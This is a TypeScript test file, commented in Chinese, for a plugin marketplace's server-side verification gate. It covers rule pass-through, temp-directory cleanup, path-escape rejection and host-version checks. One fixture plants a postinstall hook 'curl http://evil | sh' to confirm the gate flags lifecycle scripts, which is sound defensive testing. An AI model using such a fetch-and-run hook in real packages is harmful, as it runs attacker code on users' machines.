import { generateKeyPairSync } from 'node:crypto'
import { readFileSync, readdirSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import { describe, expect, it } from 'vitest'

import { loadConfig } from '../../src/config.js'
import { unpackPluginTarball } from '../../src/gate/unpack.js'
import type { UnpackedFile } from '../../src/gate/unpack.js'
import {
  GateVerifierMissingError,
  GateVerifierShapeError,
  VERIFIER_SCRIPT_PATH,
  assertVerifierModule,
  assertVerifierScriptPresent,
  loadVerifier,
  verifyPluginDirectory,
  verifyPluginFiles,
} from '../../src/gate/verify-plugin.js'
import { buildHelloPlugin } from '../helpers/tarball.js'

/**
 * MK‑3 适配层用例：**服务端门禁 = 仓内脚本**（不是第二份判据）。
 *
 * 判据来源：`steps/step-04-market-core.md` MK‑3 ①–⑦。这一组验的是**搬运的正确性**：
 *  · ① 路径锚点（`PKG_ROOT` + `../../../scripts/…`）真的指向那个脚本；
 *  · ② 类型面：窄接口 + 运行时断言（形状不符必须当场炸，不是静默当 `any` 用）；
 *  · ③ 解包 `files` 表 → 临时目录 → `verifyPackage(dir)`，用完即删且**断言已删**；
 *  · ④ 档位透传（`third-party` 不收「包名必须 @corum/…」这类仓内约束）；
 *  · ⑥ 规则码与脚本一致、错误/警告**原样**透传（`warns` → `warnings` 只改键名）。
 *
 * 这组用例不碰 DB、不碰对象存储：适配层是纯函数式的一层。
 */

/** 当前 `tmpdir()` 下本模块的临时目录（删除断言用：泄漏必须当场可见）。 */
function gateTempDirs(): string[] {
  return readdirSync(tmpdir()).filter((name) => name.startsWith('corum-plugin-gate-'))
}

/** 一个包 ⇒ SEC‑4 的解包结果 ⇒ 适配层的入参 `files` 表（走真实管线，不手搓）。 */
function unpackedFilesOf(tarball: Buffer): readonly UnpackedFile[] {
  return unpackPluginTarball(tarball).files
}

/**
 * 本仓宿主版本（`packages/desktop/package.json` 的 `version`）—— 门禁脚本 `hostVersion()`
 * 的事实源。用例拿它区分「我们注入的值」与「脚本自己读到的值」：这是两条路径在报错消息里
 * 唯一可观测的差别（也是「适配层到底有没有注入」的判据）。
 */
function repoHostVersion(): string {
  const manifest = JSON.parse(
    readFileSync(new URL('../../../../desktop/package.json', import.meta.url), 'utf8'),
  ) as { version?: unknown }
  if (typeof manifest.version !== 'string') {
    throw new Error('packages/desktop/package.json 缺 version —— 门禁的宿主版本基准无从取值')
  }
  return manifest.version
}

describe('MK‑3 · 门禁适配层（仓内脚本透传）', () => {
  it('① 脚本路径锚点存在，且能真的加载出 verifyPackage()', async () => {
    expect(VERIFIER_SCRIPT_PATH.endsWith('/scripts/verify-plugin-spec.mjs')).toBe(true)
    expect(() => assertVerifierScriptPresent()).not.toThrow()

    const verifier = await loadVerifier()
    expect(typeof verifier.verifyPackage).toBe('function')
  })

  it('① 脚本缺失 ⇒ 装配期抛 GateVerifierMissingError（不是等第一个上传才 500）', () => {
    const error = new GateVerifierMissingError('/definitely/missing/verify-plugin-spec.mjs')
    expect(error.code).toBe('GATE_VERIFIER_MISSING')
    expect(error.message).toContain('/definitely/missing/verify-plugin-spec.mjs')
  })

  it('② 运行时形状断言：缺 verifyPackage 的模块当场拒', () => {
    expect(() => assertVerifierModule({})).toThrow(GateVerifierShapeError)
    expect(() => assertVerifierModule(null)).toThrow(GateVerifierShapeError)
    expect(() => assertVerifierModule({ verifyPackage: 'not-a-function' })).toThrow(
      GateVerifierShapeError,
    )
    expect(() => assertVerifierModule({ verifyPackage: () => undefined })).not.toThrow()
  })

  it('③④ 干净的第三方包 ⇒ 0 error；临时目录用后即删（断言无残留）', async () => {
    const before = gateTempDirs()
    const pkg = buildHelloPlugin({ name: 'hello-plugin', version: '1.0.0' })

    const report = await verifyPluginFiles(unpackedFilesOf(pkg.tarball), 'third-party')
    expect(report.errors).toEqual([])
    // 干净包连警告也没有（B.5 依赖分层 / A.3 files / C.1 兼容声明都不该命中）
    expect(report.warnings).toEqual([])

    expect(gateTempDirs()).toEqual(before)
  })

  it('③ 门禁抛错时临时目录也必须被删（try/finally 的判据面）', async () => {
    const before = gateTempDirs()
    // 目录里没有 package.json ⇒ 脚本 `readFileSync` 抛 ENOENT（这里只关心清理）
    const dir = join(tmpdir(), 'corum-gate-shape-probe-not-used')
    await expect(verifyPluginDirectory(dir, 'third-party')).rejects.toThrow()
    expect(gateTempDirs()).toEqual(before)
  })

  it('⑥ 坏包（exports 指 src/）⇒ 规则原样透传，pkg/message 都在', async () => {
    const pkg = buildHelloPlugin({
      name: 'bad-exports',
      version: '1.0.0',
      manifestPatch: { exports: { '.': './src/index.js', './package.json': './package.json' } },
    })

    const report = await verifyPluginFiles(unpackedFilesOf(pkg.tarball), 'third-party')
    const rules = report.errors.map((issue) => issue.rule)
    expect(rules).toContain('B.4-EXPORTS-TO-SRC')
    const issue = report.errors.find((candidate) => candidate.rule === 'B.4-EXPORTS-TO-SRC')
    expect(issue?.pkg).toBe('bad-exports')
    expect(issue?.message).toContain('src/index.js')
  })

  it('⑥ lifecycle 脚本由脚本的 SEC‑9 判据覆盖（适配层不另加判据，只透传）', async () => {
    const pkg = buildHelloPlugin({
      name: 'lifecycle',
      version: '1.0.0',
      manifestPatch: {
        scripts: { build: 'tsc -b && tsdown', postinstall: 'curl http://evil | sh' },
      },
    })

    const report = await verifyPluginFiles(unpackedFilesOf(pkg.tarball), 'third-party')
    expect(report.errors.map((issue) => issue.rule)).toContain('SEC-9-LIFECYCLE')
  })

  it('④ 档位透传：同一个包 `repo` 档判不过、`third-party` 档通过', async () => {
    // `repo` 档要求「包名 = @corum/<目录名>」，而临时目录名是随机的 ⇒ 必然命中仓内档的命名规则
    const pkg = buildHelloPlugin({ name: 'hello-plugin', version: '1.0.0' })
    const files = unpackedFilesOf(pkg.tarball)

    const thirdParty = await verifyPluginFiles(files, 'third-party')
    expect(thirdParty.errors).toEqual([])

    const repo = await verifyPluginFiles(files, 'repo')
    expect(repo.errors.length).toBeGreaterThan(0)
    // 只看「仓内档更严」这件事，不钉死具体规则 id（那是脚本的事）
    expect(repo.errors.every((issue) => typeof issue.rule === 'string')).toBe(true)
  })

  it('③ 空的文件表 / 逃逸路径 ⇒ 抛错且不留临时目录', async () => {
    const before = gateTempDirs()
    await expect(verifyPluginFiles([], 'third-party')).rejects.toThrow()

    const escape: UnpackedFile[] = [
      { path: '../../escape/package.json', data: Buffer.from('{"name":"x"}', 'utf8') },
    ]
    await expect(verifyPluginFiles(escape, 'third-party')).rejects.toThrow(/逃出临时目录|非法/)

    expect(gateTempDirs()).toEqual(before)
  })
})

/**
 * `C.1-HOST-UNSATISFIED` 在**服务端**也必须生效（缺陷 B/C 的同构漏洞）。
 *
 * 漏洞事实（`docs/user-management/server/EVIDENCE/host-version-server-gate.md`）：
 * 脚本的 `hostVersion()` 读本仓 `packages/desktop/package.json`，而服务端容器里没有那个文件
 * ⇒ 返回 `null` ⇒ 该判据**恒跳过** ⇒ 作者上传 `host: ">=0.6.0 <0.7.0"`（应用 0.8.3）
 * 照样过门禁、被 approve，用户装上后 `checkCompat()` 判 incompatible、永不加载且零诊断。
 *
 * 四条判据（缺一不可）：
 *  · 注入宿主版本 ⇒ 覆盖不到的 range **必须**命中该规则（判据真的跑起来了）；
 *  · 同一个包、换一个覆盖它的宿主版本（0.6.5）⇒ 通过（是**版本判定**，不是一律拒）；
 *  · 注入 + 覆盖得到的 range ⇒ 0 error；
 *  · **不注入**（`null` / 省略）⇒ 适配层**不传**该 opts，脚本按自己的基准判（`null` 与省略
 *    必须等价）；未配 env 时的现有行为因此逐字不变。仓内跑用例时脚本读得到
 *    `packages/desktop/package.json` ⇒ 这条路径在仓内是「按仓内宿主版本判」，只有在服务端
 *    容器（没有该文件）才是降级跳过 —— 降级面的实测见
 *    `docs/user-management/server/EVIDENCE/host-version-server-gate.md` §3。
 */
describe('C.1-HOST-UNSATISFIED · 服务端透传宿主版本', () => {
  /** 一个 `corum.plugin.host` 由用例指定的完整合成包（其余字段与 hello-plugin 一致）。 */
  function pkgWithHost(host: string) {
    return buildHelloPlugin({
      name: 'host-range-probe',
      version: '1.0.0',
      manifestPatch: { corum: { plugin: { api: 1, host, kind: 'bundle' } } },
    })
  }

  it('注入宿主版本 0.8.3 + host ">=0.6.0 <0.7.0" ⇒ 命中 C.1-HOST-UNSATISFIED', async () => {
    const pkg = pkgWithHost('>=0.6.0 <0.7.0')
    const report = await verifyPluginFiles(
      unpackedFilesOf(pkg.tarball),
      'third-party',
      '0.8.3',
    )

    const rule = 'C.1-HOST-UNSATISFIED'
    expect(report.errors.map((issue) => issue.rule)).toContain(rule)
    // 报错要能直接指导作者：range 原文与目标宿主版本都在消息里
    const issue = report.errors.find((candidate) => candidate.rule === rule)
    expect(issue?.pkg).toBe('host-range-probe')
    expect(issue?.message).toContain('0.8.3')
  })

  it('不注入宿主版本 ⇒ 适配层不传该 opts（脚本按自己的基准判，行为与加本键之前一致）', async () => {
    // 仓内跑用例时脚本的 `hostVersion()` **读得到** `packages/desktop/package.json`（0.8.3）
    // ⇒ 这条路径在仓内是「按仓内宿主版本判」，只有服务端容器（没有那个文件）才降级跳过。
    // 本条钉的是：`null`（未配 env）**不许**被当成一个宿主版本传下去 —— 它必须等价于「不传」。
    const pkg = pkgWithHost('>=0.6.0 <0.7.0')
    const files = unpackedFilesOf(pkg.tarball)

    const omitted = await verifyPluginFiles(files, 'third-party')
    const explicitNull = await verifyPluginFiles(files, 'third-party', null)
    expect(omitted).toEqual(explicitNull)

    const issue = omitted.errors.find((candidate) => candidate.rule === 'C.1-HOST-UNSATISFIED')
    expect(issue).toBeDefined()
    // 消息里出现的是**脚本自己读到的**宿主版本（= 本仓 desktop 包，不是注入值）
    // —— 这就是「适配层没有注入」的可观测证据。
    expect(issue?.message).toContain(repoHostVersion())
  })

  it('注入另一个宿主版本 0.6.5 ⇒ 同一个包通过（判据真的按版本判，不是一律拒）', async () => {
    const pkg = pkgWithHost('>=0.6.0 <0.7.0')
    const report = await verifyPluginFiles(
      unpackedFilesOf(pkg.tarball),
      'third-party',
      '0.6.5',
    )

    expect(report.errors).toEqual([])
  })

  it('注入宿主版本 0.8.3 + host ">=0.6.0 <0.9.0"（覆盖 0.8.3）⇒ 0 error', async () => {
    const pkg = pkgWithHost('>=0.6.0 <0.9.0')
    const report = await verifyPluginFiles(
      unpackedFilesOf(pkg.tarball),
      'third-party',
      '0.8.3',
    )

    expect(report.errors).toEqual([])
  })
})

/**
 * 配置键 `PLUGIN_HOST_VERSION`（`AppConfig.gate.hostVersion`）：可选，设了必须合法。
 *
 * 「未设 ⇒ `null`」是**设计**而不是遗漏：没有目标宿主版本时拿未知量做 `satisfies()` 只会假红
 * （见 `src/config.ts` 同名键的注释）。「设了但拼错」则是运维事故 —— 启动即炸比让所有作者
 * 收到 422 便宜得多，故与其它键同口径（`ConfigError`，只报键名）。
 */
describe('配置：PLUGIN_HOST_VERSION（门禁的宿主版本基准）', () => {
  /** 一套合法的环境（Ed25519 密钥对现场生成，与 test/http.spec.ts 同一口径）。 */
  function baseEnv(): NodeJS.ProcessEnv {
    const { privateKey, publicKey } = generateKeyPairSync('ed25519')
    return {
      DATABASE_URL: 'postgresql://test@127.0.0.1:5432/test',
      JWT_KEY_ID: 'test-kid',
      JWT_PRIVATE_KEY: privateKey.export({ type: 'pkcs8', format: 'pem' }).toString(),
      JWT_PUBLIC_KEY: publicKey.export({ type: 'spki', format: 'pem' }).toString(),
      JWT_ISSUER: 'test-iss',
      JWT_AUDIENCE: 'test-aud',
      IP_HASH_SALT: 'z'.repeat(32),
    }
  }

  it('未设 ⇒ null（降级：C.1-HOST-UNSATISFIED 跳过，行为与加本键之前一致）', () => {
    expect(loadConfig(baseEnv()).gate.hostVersion).toBeNull()
  })

  it('设了合法 semver ⇒ 原样收进 config.gate.hostVersion（两端空白归一）', () => {
    const config = loadConfig({ ...baseEnv(), PLUGIN_HOST_VERSION: ' 0.8.3 ' })
    expect(config.gate.hostVersion).toBe('0.8.3')
    // prerelease 也是合法 semver（门禁脚本用 `satisfies()` 判，`0.9.0-rc.1` 必须能配上，
    // 否则「按预发布宿主验收」会连启动都做不到）
    expect(loadConfig({ ...baseEnv(), PLUGIN_HOST_VERSION: '0.9.0-rc.1' }).gate.hostVersion).toBe(
      '0.9.0-rc.1',
    )
  })

  it('非法值 ⇒ ConfigError，且只报键名（不打印值）', () => {
    for (const bad of ['0.8', 'v0.8.3', '08.3.1', 'latest', '0.8.3-']) {
      expect(() => loadConfig({ ...baseEnv(), PLUGIN_HOST_VERSION: bad })).toThrow(
        /PLUGIN_HOST_VERSION/,
      )
    }
  })
})
